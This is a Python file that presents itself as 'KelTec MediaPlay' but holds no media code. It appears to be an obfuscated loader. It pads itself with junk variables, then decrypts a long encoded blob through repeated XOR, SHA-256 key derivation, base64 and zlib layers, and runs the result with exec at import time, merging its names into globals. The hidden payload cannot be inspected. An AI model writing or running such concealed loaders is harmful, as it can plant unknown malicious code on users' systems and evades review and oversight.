# -*- coding: utf-8 -*-
# KelTec MediaPlay 

_lx0_0 = 767057 ^ 479073
_lx1_1 = len("86b018")
import zlib as _z,base64 as _b,hashlib as _h,sys as _s,os as _o
_lx2_2 = abs(-551232)
_lx3_3 = 769751 * 0
_lx4_4 = 526744 ^ 864852
_K = '2a3bea8f2eee451b09e5c3a9dc337ab8e37f80c3eaffb21a804c7400cf881a5e'
_M = 'OSMciLuecReFAw=='
_D = '=4QX7xoNvvgwDGmLWSGCmqQoaN8fUHtA53uVM+sZWBLum+bcDohfHNb9MUiU/FPzX6CMZ1WAg/9sK0DGgHf/kTIV1Nr06vVRslqjsOQb1OaY84UZeDzfIoxTCVyJgq/CwyUw0mTnvA94pa/cVE1fUqjJqv4gAF91AVwa7wDWRxqGI/oKRK/3v0oTzWYI+npJK0XSKPI4R58tzlN7iVqSUbo23fJ70iJ/YSYp5kRZXqFIh0p9NvjMfasHDqMsIT33ZPDVSbycuAAqcJ58lK0Wx+OWlHjjjsUPdWro5Ha6JcVeBnTfiADXbw9Zo0un0s20K0+0f556lhVNO+pptTTMM8X7Lw3Khv4rAM1LUwE/BtYBZNl4m/T76vXGUNptYD9krUEEzliVc2/9UNwcAkLufgr3mupdJudC0b18Mr9L+WG07u9YMv2ZvkqS+DwnJ9B1Rao1CGkMmDjc/tz1xoVFwmpIHirua0KC/AVLIDcvM24EYkpf4CzQ7i9NMyFACVT2Jw1v6YEHpsqzryOh+ko5sqKzxVl65znzIB72pem50bbXOMuYRv/E5WxGXvxg4iwWMhC7F/Fq5jjubWzD18hxkDjFidfSY70eAzB2n99Q5RWF5BbyeaOHQekmrF9IyO3eEX98KoUaQw6FDI1f+0AUqeM/dfBKPrQwNX7gKyyYWda0D5cvzWUobr85P0k042Q/RRjvPZrlPqYSHhMuJ7DzsqK4nw9iWTNIUBNFXLVgMYbDtab9d8bjYT0UlwaHMMmS+aXPFNv/EAtTex61DGJVlIX+oy5MR53F1dXu6JzqAevIobssjy7kkJ9v88Q51nRYX4wOzOitFGJn3OoKNwE2mdzpXULE3QBW5xfdBIvsSTGDwqn1uTiQB0CvM4YGJYXPvjZV7+e2tea0h4JM5bsSWSE5Fh1mT4BfsmcA0RD9V0YBQgr7rheyhlPlVkkn1D92OyxmCIim/TKeYAvp97HA8eeBePvRpmEHIqbVUkDl6DE+BDE7wwzQwPpGAOWUpZh0ROExF+vI+abkG5Wwqs0Ns+w0QQGtkIjbBZOklcPK3lP2JuKZvnB/YlNgs3rIMKnVK2X57NFNJotAk/QPsG0D/9/1KJJHwv8wuRz1a9WZDDvUe1fxsM0LCrpn7jy85ucnYRi6D0PGebuzIRrurGrIRzfPXgQBuv718+82KwtL4WRDamT355GF8H2qj0inb2sexrwmsKR4hZHmVtq5GfxzTOioMSaeOk8UVuKOyCJJw4R0pWR7/1l89QhzzBYQdXfw18ZyP6gR5k1WuL9kP1ZGYmlC+9rCRcvO9peYV25eHOiS4yAwi6Bol32rvVmRSWaa9L00WKXt3bdwRVxwTgL26U3yR64Q1CYKUUl0UKDPoDSEqdWtbYWqEl0TigG8bNQuFFuvLMlXS2DB0WotYZ3Q4N2syNafZqO/tD8RlucnNwvhshB4MBhznr07h091YR6pkDLIQ15FQyuSJRIYbTczQl/9hQLa+xAC3oWjJSNV4U6cHjFIeyzBUgC8eY4Mt4ee3c4ot3hJVW6ixtzKomBBhaIGhZHHM179roFiGKjfy6mcjz93Qyrq/jSp1dIDt+TGBqKPbZcdSGjqdawfcUNOIoz3gQB1HVuOyy/jmNJsQQru+S5QgJ1Eqi8LEnVjnxBexWMKaxw8Jsmjfm1RRzBoF5uAmY5l81r1mg1fi8xdRT+B0us2d0cNUqQcZVsx6PEI8SUwdB1V9DjdddGEO8Z4yy88vnq3ivbeQWW4bFOTiB/Xp9T9h58PRFbyIYs6+pmtA/GjtKfk51G8OTRGTViq/oncnK8C2nAQROv4S5ITYTUfDq0iLz3hzhPT'

def _xr(d,k):
    kl=len(k);return bytes(d[i]^k[i%kl] for i in range(len(d)))
def _dk(sd,c):
    return _h.sha256((_K+sd+str(c)).encode('utf-8')).digest()
def _dc(s,c,sd):
    r=_b.b64decode(s[::-1]);return _z.decompress(_xr(r,_dk(sd,c))).decode('utf-8')
def _run():
    mk=_h.sha256(_K.encode('utf-8')).digest()
    meta=_xr(_b.b64decode(_M),mk).decode('utf-8').split(':',2)
    sd=meta[0];nc=int(meta[1])
    d=_D
    for c in range(nc-1,-1,-1):d=_dc(d,c,sd)
    idx=d.find('||')
    src=d[idx+2:] if idx!=-1 else d
    _e={'__name__':'__main__','__file__':__file__}
    exec(compile(src,'<mediaplay>','exec'),_e)
    return _e
_e=_run()
globals().update({_k:_v for _k,_v in _e.items() if not _k.startswith('_')})
